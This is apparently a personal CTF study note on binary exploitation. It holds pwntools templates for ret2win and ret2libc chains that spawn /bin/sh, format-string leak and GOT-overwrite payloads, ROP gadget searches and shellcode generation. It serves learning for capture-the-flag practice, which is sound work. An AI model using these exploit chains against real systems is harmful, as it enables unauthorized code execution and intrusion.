# 💥 Binary Exploitation (Pwn) Master

> Back to [[../00-INDEX/CTF-MASTER-INDEX|Master Index]]
> Related: [[../06-Reverse/Reverse-Master]]

---

## Sub-Pages

- [[Buffer-Overflow]] — Stack-based BOF, ROP chains
- [[Format-String-Attacks]] — `%n`, `%x`, `%p` exploits
- [[Heap-Exploitation]] — Heap basics for CTF

---

## 🧠 Pwn Mindset

Pwn is the hardest CTF category but most valuable. In jeopardy CTF:
- Easy pwn: basic stack buffer overflow, ret2win
- Medium pwn: canary bypass, ROP chains
- Hard pwn: heap exploitation, ASLR+PIE bypass

**Always check binary protections first!**

---

## ⚡ Pwn Quick Start

```bash
# 1. Check protections
checksec ./binary
file ./binary
strings ./binary | grep -i flag

# 2. Run it
./binary
# OR
nc TARGET PORT

# 3. Static analysis
objdump -d ./binary | less
strings ./binary
nm ./binary  # Symbols

# 4. Dynamic analysis
ltrace ./binary   # Library calls
strace ./binary   # System calls
gdb ./binary
```

---

## checksec — Security Protections

```bash
# Install
pip install pwntools   # includes checksec
checksec --file=./binary

# Output explained:
# RELRO:    Full RELRO → GOT is read-only (hard to overwrite)
# STACK:    Canary found → Stack cookie must be leaked/bypassed
# NX:       NX enabled → Can't execute shellcode on stack
# PIE:      PIE enabled → Addresses are randomised (ASLR)
# RUNPATH:  hijackable path
```

| Protection | Bypassed by |
|---|---|
| No NX | Execute shellcode directly |
| No PIE | Fixed addresses for ROP gadgets |
| No Canary | Simple ret2win without leaking |
| No RELRO | GOT overwrite |
| All disabled | Classic shellcode + NOP sled |
| All enabled | Complex heap/ROP, need leak first |

---

## pwntools (Python Exploit Framework)

```python
from pwn import *

# Setup
context.arch = 'amd64'  # or 'i386'
context.os = 'linux'
context.log_level = 'debug'  # or 'info'

# Connect
p = process('./binary')         # Local
p = remote('TARGET', PORT)      # Remote
p = gdb.debug('./binary')       # GDB debugging

# Sending data
p.send(b'data')
p.sendline(b'data\n')
p.sendlineafter(b'prompt:', b'data')
p.sendafter(b'prompt:', b'data')

# Receiving data
p.recv(n)           # Receive n bytes
p.recvline()        # Receive until \n
p.recvuntil(b'xyz') # Receive until "xyz"
p.recvall()         # Receive everything

# Packing integers
p64(0xdeadbeef)   # 64-bit little endian
p32(0xdeadbeef)   # 32-bit little endian

# Unpacking received data
u64(data[:8])     # Unpack 8 bytes to int
u32(data[:4])

# Interactive mode (when you get a shell)
p.interactive()

# ELF analysis
elf = ELF('./binary')
elf.symbols['main']   # Address of main
elf.got['printf']     # GOT entry for printf
elf.plt['printf']     # PLT entry for printf
elf.bss()             # BSS section address

# ROP
rop = ROP(elf)
rop.call('win')
rop.chain()           # Get ROP chain bytes
```

---

## Buffer Overflow — ret2win

### Concept

```
If you can overflow the stack and overwrite the return address,
you redirect execution to any function (e.g., "win" function that prints flag).
```

### Step 1: Find Offset (Crash Point)

```python
from pwn import *

p = process('./binary')

# Method 1: Cyclic pattern
payload = cyclic(200)
p.sendline(payload)
p.wait()

# In gdb — see what's in RIP/EIP
# gdb> info registers
# gdb> cyclic_find(0x6161616e)   # Value in RIP
offset = cyclic_find(0x6161616e)
print(f"Offset: {offset}")

# Method 2: Manual binary search
# Try 50, 100, 150... find where it crashes
```

### Step 2: Find Win Function Address

```bash
# With symbols
nm ./binary | grep win
objdump -d ./binary | grep win

# In pwntools
elf = ELF('./binary')
win_addr = elf.symbols['win']
print(hex(win_addr))
```

### Step 3: Write Exploit

```python
from pwn import *

elf = ELF('./binary')
p = process('./binary')  # or remote(...)

# Find win function
win = elf.symbols['win']

# Craft payload
offset = 40  # Found from cyclic
payload = b'A' * offset
payload += p64(win)   # Overwrite return address

p.sendlineafter(b':', payload)
p.interactive()
```

---

## Buffer Overflow — ret2libc (No Win Function, NX Enabled)

```python
from pwn import *

elf = ELF('./binary')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
rop = ROP(elf)

p = process('./binary')

# Step 1: Leak libc address via puts/printf
plt_puts = elf.plt['puts']
got_puts = elf.got['puts']
main_addr = elf.symbols['main']

pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]

# Stage 1: Leak puts() address
payload = flat(
    b'A' * OFFSET,
    pop_rdi,
    got_puts,
    plt_puts,
    main_addr   # Return to main after leak
)
p.sendlineafter(b':', payload)

# Receive leak
puts_leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = puts_leak - libc.symbols['puts']
print(f"Libc base: {hex(libc.address)}")

# Step 2: Return to system('/bin/sh')
system = libc.symbols['system']
bin_sh = next(libc.search(b'/bin/sh'))

payload2 = flat(
    b'A' * OFFSET,
    ret,          # Stack alignment for system()
    pop_rdi,
    bin_sh,
    system
)
p.sendlineafter(b':', payload2)
p.interactive()
```

---

## ROP Gadgets

```bash
# Find gadgets
ROPgadget --binary ./binary
ROPgadget --binary ./binary --rop   # ROP chains only
ROPgadget --binary ./binary | grep "pop rdi"
ROPgadget --binary ./binary | grep ": ret$"

# ropper
ropper -f ./binary
ropper -f ./binary --search "pop rdi"

# pwntools
from pwn import *
elf = ELF('./binary')
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
```

---

## Format String Attacks

### Detection

```
# If input is reflected back, try:
%x%x%x%x
%p%p%p%p
%s%s%s%s

# If you see hex addresses in output → format string bug!
```

### Leak Stack Values

```python
# Find position of your input on stack
payload = b'AAAA.%p.%p.%p.%p.%p.%p.%p.%p'
# Look for 0x41414141 in output → that's your position

# Direct parameter access
payload = b'%7$p'   # Read 7th parameter directly
payload = b'%7$s'   # Read string at 7th parameter (dereference)
```

### Leak libc / Addresses

```python
from pwn import *

p = process('./binary')

# Leak addresses from stack
payload = b'%1$p|%2$p|%3$p|%4$p|%5$p|%6$p|%7$p|%8$p'
p.sendline(payload)
output = p.recvline()
print(output)
# Identify which leaked value is a libc/stack/elf address
```

### Write to Arbitrary Address (%n)

```python
# %n writes number of chars printed so far to pointer
# Use pwntools fmtstr_payload helper

from pwn import *
elf = ELF('./binary')

# Overwrite GOT entry
target = elf.got['exit']   # Overwrite exit()
value = elf.symbols['win']  # With win()

payload = fmtstr_payload(OFFSET, {target: value})
p.sendline(payload)
```

---

## GDB / pwndbg Quick Reference

```bash
# Install pwndbg (enhanced gdb)
git clone https://github.com/pwndbg/pwndbg
cd pwndbg && ./setup.sh

# Basic commands
gdb ./binary

# Pwndbg specific
(gdb) start           # Start and break at main
(gdb) c               # Continue
(gdb) ni              # Next instruction
(gdb) si              # Step into
(gdb) disas main      # Disassemble function
(gdb) x/20gx $rsp     # Examine stack (64-bit)
(gdb) x/s 0xADDRESS   # Read string at address
(gdb) info registers  # Show all registers
(gdb) info functions  # List functions
(gdb) b *0xADDRESS    # Breakpoint at address
(gdb) b main          # Breakpoint at function
(gdb) r ARGS          # Run with args
(gdb) p system        # Print address of symbol
(gdb) checksec        # Check protections (pwndbg)
(gdb) cyclic 200      # Generate cyclic pattern (pwndbg)
(gdb) cyclic -l VALUE # Find offset (pwndbg)
(gdb) rop             # Search ROP gadgets (pwndbg)
(gdb) vmmap           # Memory map (pwndbg)
```

---

## Shellcraft (pwntools)

```python
from pwn import *
context.arch = 'amd64'
context.os = 'linux'

# Generate shellcode
sc = shellcraft.sh()           # /bin/sh
sc = shellcraft.linux.sh()     # Linux shell
sc = shellcraft.amd64.linux.sh()

# Assemble to bytes
shellcode = asm(sc)
print(shellcode.hex())

# Custom shellcode
sc = shellcraft.linux.read(0, 'rsp', 100)
sc += shellcraft.linux.write(1, 'rsp', 100)
shellcode = asm(sc)
```

---

## Quick Exploit Template

```python
from pwn import *

# Change these
BINARY = './binary'
HOST = 'TARGET_IP'
PORT = 1234
REMOTE = False

elf = ELF(BINARY, checksec=False)
context.binary = elf

if REMOTE:
    p = remote(HOST, PORT)
else:
    p = process(BINARY)

# ============ EXPLOIT BELOW ============
OFFSET = 40

payload = flat(
    b'A' * OFFSET,
    elf.symbols['win']
)

p.sendlineafter(b':', payload)
p.interactive()
```

---

## 🔗 Continue to...

- [[Buffer-Overflow]] — BOF deep dive with examples
- [[../06-Reverse/Reverse-Master]] — Understand the binary first
- [[../10-Methodology/CTF-Methodology]] — General workflow
